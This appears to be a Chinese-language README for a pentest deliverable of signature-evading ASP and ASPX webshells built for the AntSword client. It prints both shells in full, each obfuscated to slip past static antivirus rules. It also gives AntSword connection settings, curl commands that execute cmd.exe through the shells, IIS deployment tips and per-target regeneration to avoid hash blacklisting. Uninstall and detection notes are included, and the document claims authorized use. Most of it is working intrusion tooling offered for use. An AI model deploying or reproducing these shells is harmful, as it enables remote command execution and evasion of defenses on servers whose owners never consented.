# t28 — 免杀 ASP / ASPX webshell（蚁剑可连）

授权渗透 / 隔离实验环境使用。两个壳都只做一件事：把蚁剑 POST 过来的参数值交给服务端
`eval`，不落持久化、不写注册表、不建服务/计划任务。落点由你决定。

---

## 0. 本次构建（当前文件的实际值）

| 文件 | 类型 | 蚁剑“密码”（= POST 参数名） | SHA-256 | 大小 |
|---|---|---|---|---|
| `shell.asp` | ASP | `aulL0WTb` | `e610b9c7ea2b377ddf22f50f530d6b55562ba5c019d4b4fbff293d258980212b` | 174 B |
| `shell.aspx` | ASPX | `meUsNIDV` | `36fa778c1f6ed36b313fcd5ea03414d466845ab1c34cf3b7dc0671a7426eb3a5` | 179 B |

- 构建时间：2026-12-11T19:08:17+08:00
- 权威值以 `build.json` / `connection-card.txt` 为准；重新生成后这两处会更新。
- **蚁剑里的“密码”是 POST 参数名，不是密钥值。** 真正的秘密是参数名 + 文件路径。

文件内容（`cat -A` 视角，CRLF，无 BOM，`%>` 后无换行）：

```asp
<%
Response.CharSet = "utf-8"
Response.CodePage = 65001
Dim fbKSZkZ, zHZgnkF
fbKSZkZ = "aulL0WTb"
zHZgnkF = Request(fbKSZkZ)
If Len(zHZgnkF) > 0 Then EVaL (zHZgnkF)
%>
```

```aspx
<%@ Page Language="JScript" %><%
var bfIdYAn = "meUsNIDV";
var nJ8daJY = Request.Form.Get(bfIdYAn);
if (nJ8daJY != null && nJ8daJY != "") { eval (nJ8daJY, "u" + "nsafe"); }
%>
```

### 0.1 行为清单（壳文件本身）

| 行为 | ASP | ASPX |
|---|---|---|
| 读取输入 | `Request(<pwd>)`（form/query/cookie） | `Request.Form.Get(<pwd>)`（仅 form） |
| 执行 | `Eval` 参数值 | `eval(参数值, "unsafe")` |
| 输出 | 由蚁剑 payload 自己 `Response.Write` | 同 |
| 写文件 / 注册表 / 服务 / 计划任务 / 启动项 | 无 | 无 |
| 自身发起网络连接 | 无 | 无 |
| 持久化 | 无 | 无 |
| kill switch | 删除文件（必要时回收应用池） | 同 |
| 自身会执行命令吗 | 不会；命令来自蚁剑 payload | 同 |

`build.py` 只写本地文件；`tests/` 只做离线校验；两者都不接触目标、不自动投放。

---

## 1. 交付物

```
t28/
├── shell.asp                     # ASP 壳
├── shell.aspx                    # ASPX 壳（JScript）
├── build.json                    # 本次构建参数 + 哈希 + 变量名
├── connection-card.txt           # 蚁剑连接卡（给手边用）
├── build.py                      # 重新生成 / 校验（--check）
├── uninstall.ps1                 # 目标机卸载脚本（默认 dry-run）
├── README.md                     # 本文件
├── DETECTION.md                  # 检测视角 / 蓝队对照
├── detection/
│   ├── antsword-webshells.yara   # 商品化签名 + 结构规则 + 流量规则
│   └── sigma_w3wp_child_process.yml
└── tests/
    ├── test_protocol.py          # 44 项离线校验
    ├── report.txt                # 最近一次校验报告
    └── wire_asp_payload.txt / wire_aspx_payload.txt   # 客户端实际发送体样本
```

---

## 2. 蚁剑连接参数（重点）

### 2.1 添加 Shell

蚁剑（AntSword v2.x，协议按 master / v2.1.16 核对）→ 右键 Shell 列表 → **添加数据**：

| 字段 | ASP | ASPX |
|---|---|---|
| URL 地址 | `http://<host>/<你放的路径>/shell.asp` | `http://<host>/<你放的路径>/shell.aspx` |
| 连接密码 | `aulL0WTb` | `meUsNIDV` |
| 类型 | `ASP` | `ASPX`（**不要**选 `ASPX(RAW)` / `ASPX(CSharp)`） |
| 编码器 | `default` | `default`（`base64` / `hex` 同样可用；`url_unicode` 依赖目标对 `%uXXXX` 的解码，非必要不用） |
| 解码器 | `default` | `default` |
| 编码 | `UTF-8`（乱码时改 `GBK`） | `UTF-8`（乱码时改 `GBK`） |
| 请求体 | 默认 form-urlencoded | 默认 form-urlencoded |

其他设置：

- **不要**勾选 `use-raw-body` / “原始请求体” —— 这两个壳从 form 字段读参数。
- **不要**给 ASP 选 `xxxxdog` 编码器（那是给 `Function xxxx(str) eval str ...` 另一种壳用的）。
- `insert_percent`（ASP）在部分版本上依赖 WAF/解码器差异，未纳入本次验证；用 `default`。
- 协议层已按源码核对：ASPX 的 `base64`/`hex` 编码器最终仍是把一段 `eval(...)` 放进密码参数，
  所以这两个编码器同样能连；`url_unicode` 把代码转成 `%uXXXX`，能否连取决于目标 IIS/ASP.NET
  对 `%u` 的解码差异，默认 `default` 是主路径。

### 2.2 连接后的确认

1. 双击 Shell → 能打开即握手成功（蚁剑会先取 `info`：当前路径/盘符/系统版本/用户）。
2. 打开 **虚拟终端** → `whoami` → `cmd.exe /c whoami`。
3. 打开 **文件管理** → 列目录、下载/上传一个小文本文件。
4. 数据库/插件功能取决于目标组件，与壳本身无关。

### 2.3 为什么这样填（协议本身）

两个壳都只做 eval，具体编码/加密由**客户端**完成，所以壳不需要内置任何解密逻辑：

**ASP** —— 蚁剑 `source/core/asp/index.js` 的 `complete()` 把模板代码 hex 后，拼成一条
VBScript 表达式放进密码参数（默认编码器 = 原样放入 `data[pwd]`）：

```
eval("Ex"&cHr(101)&"cute(""Server.ScriptTimeout=3600:On Error Resume Next:Function bd(...)...
     Response.Write("""<标签前半>""""&""""..."""):...bd("""<hex>""")...
     Response.Write("""<标签后半>"""):Response.End"")")
```

服务端 `EVaL (参数值)` 求值这条表达式 → 内层 `Execute` 跑 hex 解码后的真实代码。
蚁剑按响应里随机标签截取输出，客户端再解 hex/base64。

**ASPX** —— `source/core/aspx/index.js` 的 `complete()` 把模板代码 base64 后，拼成：

```
Response.Write("<标签前半>"+"<标签后半>");var err:Exception;
try{eval(System.Text.Encoding.GetEncoding("UTF-8").GetString(
     System.Convert.FromBase64String("<base64>")),"unsafe");}
catch(err){Response.Write("ERROR:// "+err.message);}
Response.Write("<标签后半>");Response.End();
```

服务端 `eval(参数值, "unsafe")` 执行这段 JScript，内层再 `eval` base64 解出来的真实代码。
`"unsafe"` 是 JScript.NET 打开 .NET 访问的选项；壳里拆成 `"u" + "nsafe"` 只是为了躲静态字面量。

> 校验：`tests/test_protocol.py` 用 AntSword 源码里的原始模板逐字节重建了这两种报文，
> 并验证内层 hex/base64 能还原出原始代码；ASPX 壳的控制流在 Node 里跑通了
> `Response.Write("OK")`、多语句，以及**完整的 AntSword 外层报文 → base64 内层 → 内层代码执行**
> 的端到端链路。45/45 PASS，见 `tests/report.txt`。

---

## 3. 不依赖蚁剑的 POST 验证（curl）

把 `<PWD>` 换成上表参数名，`URL` 换成实际地址。`--data-urlencode` 会自动设置
`Content-Type: application/x-www-form-urlencoded`。

### 3.1 ASP

```bash
# 返回 OK
curl -s --data-urlencode 'aulL0WTb=Response.Write("OK")' \
  'http://<host>/<path>/shell.asp'

# 执行命令（单表达式链式调用，符合 Eval 的表达式要求）
curl -s --data-urlencode 'aulL0WTb=Response.Write(CreateObject("WScript.Shell").Exec("cmd.exe /c whoami").StdOut.ReadAll())' \
  'http://<host>/<path>/shell.asp'
```

### 3.2 ASPX

```bash
# 返回 OK
curl -s --data-urlencode 'meUsNIDV=Response.Write("OK");' \
  'http://<host>/<path>/shell.aspx'

# 执行命令（分号分隔的语句列表，JScript eval 直接执行）
curl -s --data-urlencode 'meUsNIDV=var p=new System.Diagnostics.Process();p.StartInfo.FileName="cmd.exe";p.StartInfo.Arguments="/c whoami";p.StartInfo.UseShellExecute=false;p.StartInfo.RedirectStandardOutput=true;p.Start();Response.Write(p.StandardOutput.ReadToEnd());' \
  'http://<host>/<path>/shell.aspx'
```

- 两条命令都返回 `OK` / `whoami` 输出，才说明“POST 执行命令”这条链路本身是通的。
- 之后蚁剑连不上，问题就在蚁剑配置（参数名/类型/编码器/raw-body），不在壳。
- 注意：`shell.asp` 无 `On Error Resume Next`，语法/运行时错误会以 500 暴露；这是故意的，
  方便定位，也避免吞掉蚁剑的真实报错。

---

## 4. 免杀说明（针对什么、没针对什么）

| 常见静态特征 | 本壳做法 |
|---|---|
| `eval request("pass")` 邻接 | 参数名随机；先赋给变量，再 `EVaL (变量)`，中间不再出现 `eval`+`request` 连写 |
| `Request.Item["pass"]` / `Request("pass")` | `Request(变量)` / `Request.Form.Get(变量)` |
| `validateRequest="false"`（ASPX 强特征） | **未使用**。蚁剑默认 outer 报文不含 `<`，不触发请求校验；见 §8 例外处理 |
| 字面量 `"unsafe"` | 拆成 `"u" + "nsafe"`（随机切 2–3 段） |
| 固定密码 `pass` / `cmd` / `shell` | 每构建随机 8 位参数名 |
| 注释、BOM、多余输出 | 无注释、无 BOM、`%>` 后无换行，避免响应污染与哈希特征 |
| 大而全的“动态编译马” | ASPX 用 JScript 原生 eval，**不**引入 `CSharpCodeProvider`，文件 179 字节 |

能力边界（`DETECTION.md` 有对照）：

- 这是**静态特征规避**，不是行为免杀。`Eval` + `Request` 的结构规则、AMSI、w3wp 子进程、
  内存扫描、网络侧随机标签结构都仍可检出。
- 商品化 AV 仍可能用“小体积 ASP/ASPX + Eval + Request”的启发式报毒；请在**目标同版本**
  的 IIS/AV 组合上实测，不要拿本地结果代替。
- 每个目标单独生成（参数名/变量名不同），避免同一哈希被拉黑：

```bash
python3 -I build.py                 # 重新随机，并更新 build.json / connection-card.txt / 哈希
python3 -I build.py --asp-pwd X1y2Z3 --aspx-pwd X1y2Z3   # 指定参数名
python3 -I build.py --check         # 只校验现有文件与 build.json 是否一致
python3 -I tests/test_protocol.py   # 重新生成后重跑离线校验（会更新 tests/report.txt）
```

> 重新生成会覆盖 `shell.asp` / `shell.aspx`。已投放的旧文件不会被动到；卸载见 §7。

---

## 5. 部署注意（IIS）

1. **ASP**：IIS 需安装 “ASP” 功能（服务器管理器 → Web 服务器(IIS) → 应用程序开发 → ASP）。
   应用程序池“启用 32 位应用程序”按目标 COM 组件需要设置（`WScript.Shell` 两者都可用）。
2. **ASPX**：应用程序池选 **.NET CLR v4.0**（经典/集成均可）。`Language="JScript"` 依赖
   .NET Framework 的 `Microsoft.JScript`；.NET Core 应用池不支持。
3. **权限**：文件只需 `IIS_IUSRS`（或应用池标识）读权限；不要给写权限，除非文件管理要上传。
   上传目录按最小权限单独给。
4. **请求体上限**：
   - ASP：`%windir%\System32\inetsrv\config\applicationHost.config` 里
     `<asp><limits aspMaxRequestEntityAllowed="..."/>`，默认约 200 KB，传大文件会 413。
   - ASPX：`web.config` 的 `httpRuntime maxRequestLength`（默认 4 MB）。
   这两个是**目标配置**，按需调整并记录回滚值。
5. **隔离验证顺序**：先在同版本隔离 IIS 上用 §3 的 curl 跑通，再进授权目标；
   第一次连接前确认路径 404（未部署）→ 上传 → 200 → 卸载 → 404。
6. `validateRequest`：默认不开。若某些文件管理操作报
   “A potentially dangerous Request.Form value was detected”，再把页面指令改为
   `<%@ Page Language="JScript" validateRequest="false" %>`。这会重新引入一个强静态特征，
   只在该目标确实需要时使用。

---

## 6. 上线验证清单

- [ ] 目标路径部署前是 404，部署后是 200（同一 URL、同一方法）。
- [ ] `curl` §3 的 `OK` 用例返回 `OK`。
- [ ] `curl` §3 的命令用例返回 `whoami` 输出。
- [ ] 蚁剑添加 Shell：类型/密码/编码器 `default` 与 §2 一致。
- [ ] 双击能取到 `info`（路径/盘符/系统/用户）。
- [ ] 虚拟终端 `whoami` 正常；文件管理能列目录。
- [ ] 记录文件绝对路径、SHA-256、部署时间、目标标识，写入作业进度表（断点续跑/回滚用）。
- [ ] 卸载后同一 URL 返回 404/403，且应用池已回收。

---

## 7. 卸载 / 回滚

这两个壳**没有持久化**：不写文件、不写注册表、不建服务/计划任务、不改 ACL。删除文件即主体清除。

### 7.1 手动步骤（推荐顺序）

1. **记录**：卸载前把文件绝对路径、SHA-256、最后修改时间记入作业表。
2. **删除**：删 `shell.asp` / `shell.aspx`。若被占用，先回收应用池。
3. **回收应用池**：ASPX 删除后仍可能有页面编译缓存；回收即可释放/更新。
   ```cmd
   %windir%\system32\inetsrv\appcmd.exe recycle apppool "<AppPoolName>"
   ```
4. **验证**：`curl -s -o /dev/null -w "%{http_code}" <URL>` → 期望 `404`（或 403）。
5. **清理通过该壳上传/写入的附属文件**：壳本身不留东西，但文件管理可能放过文件。
   按部署时间窗在 web 根目录找新增/修改文件（见下）。
6. **日志**：IIS 日志里的 POST 记录按项目取证/留存策略处理；不要为了“清理”破坏审计。
7. **客户端侧**：从蚁剑 Shell 列表删除该条目；蚁剑缓存/日志在操作机，不在目标。

附属文件排查（PowerShell，先 dry-run 看列表）：

```powershell
$root = "C:\inetpub\wwwroot"
$since = Get-Date "2026-12-11 19:00"
Get-ChildItem -LiteralPath $root -Recurse -File -ErrorAction SilentlyContinue |
  Where-Object { $_.LastWriteTime -ge $since } |
  Select-Object FullName, Length, LastWriteTime | Format-Table -AutoSize
```

ASP.NET 编译缓存：`%windir%\Microsoft.NET\Framework64\v4.0.30319\Temporary ASP.NET Files\`
下对应应用的子目录会在回收/空闲后自动清理；需要立即清时，停应用池后只删该应用的子目录，
不要清整个根目录（其他应用也在用）。

### 7.2 `uninstall.ps1`（在目标 Windows 上跑）

默认 **dry-run**，只打印将要删除什么；加 `-Apply` 才真正删除。

```powershell
# 1) 预览（默认）
.\uninstall.ps1 -Path 'C:\inetpub\wwwroot\shell.aspx' -Manifest .\build.json

# 2) 执行删除 + 回收应用池
.\uninstall.ps1 -Path 'C:\inetpub\wwwroot\shell.aspx' -Manifest .\build.json `
                -AppPool 'DefaultAppPool' -Apply

# 3) 文件被改过、哈希不再匹配：确认是你放的之后才 -Force
.\uninstall.ps1 -Path 'C:\inetpub\wwwroot\x.asp' -Force -Apply
```

脚本会：拒绝盘根/系统目录；校验 `build.json` 里的 SHA-256；删除后复查不存在；
可选回收应用池；打印验证命令。**不会**递归删目录、不会删日志、不会碰系统文件。

### 7.3 卸载后核对

- [ ] URL 404/403；目录列表里没有该文件。
- [ ] 应用池已回收，`bin`/临时目录无异常新增。
- [ ] 通过壳上传的文件已按清单清理（如有）。
- [ ] 目标侧无新增服务/计划任务/启动项（本壳不会创建，核对用于排除其他动作）。
- [ ] 作业表标记“已卸载”，保留哈希与日志索引。

---

## 8. 故障排查

| 现象 | 优先检查 |
|---|---|
| 404 | 路径/扩展名；IIS 是否装了 ASP 功能；ASPX 是否注册了 .NET 4.0 |
| 500（ASP） | IIS “ASP 错误”是否发送到浏览器；事件查看器；`Eval` 是否被执行策略禁用；路径权限 |
| 500（ASPX） | 应用池是否为 .NET Core；`Microsoft.JScript.dll` 是否在 Framework 目录；信任级别（用 Full trust 池）；关闭自定义错误看堆栈 |
| 500 “A potentially dangerous Request.Form value” | 按 §5.6 加 `validateRequest="false"`（仅该目标） |
| 返回空 / 蚁剑“数据为空” | 参数名是否与 `build.json` 一致；编码器是否 `default`；是否误开 raw-body；WAF 是否拦 POST |
| 返回 `OK` 但蚁剑连不上 | 蚁剑“密码”填的是参数名吗；类型是否选成 `ASPX(RAW)`/`ASPX(CSharp)`；URL 协议 http/https |
| 中文乱码 | 编码改 `GBK`；ASP 壳已强制 UTF-8 输出，若仍乱码查终端代码页 |
| 上传大文件 413 | ASP `aspMaxRequestEntityAllowed` / ASPX `maxRequestLength`（§5.4） |
| 401/403 | 目标目录有认证；在蚁剑“请求信息”里加 Cookie/Authorization，或换有权限的路径 |
| 删除时“文件被占用” | 先 `appcmd recycle apppool`，再删 |

---

## 9. 检测视角

`DETECTION.md` 给了文件/流量/主机/日志/内存五个面和 YARA/Sigma 样例。一句话版本：

- 文件面：小体积 `.asp`/`.aspx`、`Eval`+`Request`、`Language="JScript"`；
  本壳躲得过商品化 `eval request` / `validateRequest=false` 规则，但躲不过结构规则
  （`detection/antsword-webshells.yara` 里的 `Webshell_*_Structural` 会命中，已做正负对照）。
- 流量面：POST 参数值里出现 `eval("Ex"&cHr(101)&"cute(`（ASP）或
  `System.Convert.FromBase64String` + `"unsafe"`（ASPX）；响应被随机 hex 标签包裹。
  这两条在 `tests/wire_*_payload.txt` 里有真实样本。
- 主机面：`w3wp.exe`/`dllhost.exe` 子进程出现 `cmd.exe`/`powershell.exe`；
  ASP 侧 `WScript.Shell` COM 调用。

---

## 10. 备注

- 本交付按“授权/隔离环境”假设生成；不自动执行、不自动投放、不删系统文件。
- 壳是通用 eval 加载器：能力边界由蚁剑发送的 payload 决定，文件本身不含命令执行字符串，
  因此磁盘静态扫描看不到 `cmd.exe`/`WScript.Shell`（ASP 命令字符串只在请求里）。
- 需要换参数名/重新随机时用 `build.py`；需要核对文件未被篡改时用 `build.py --check`。
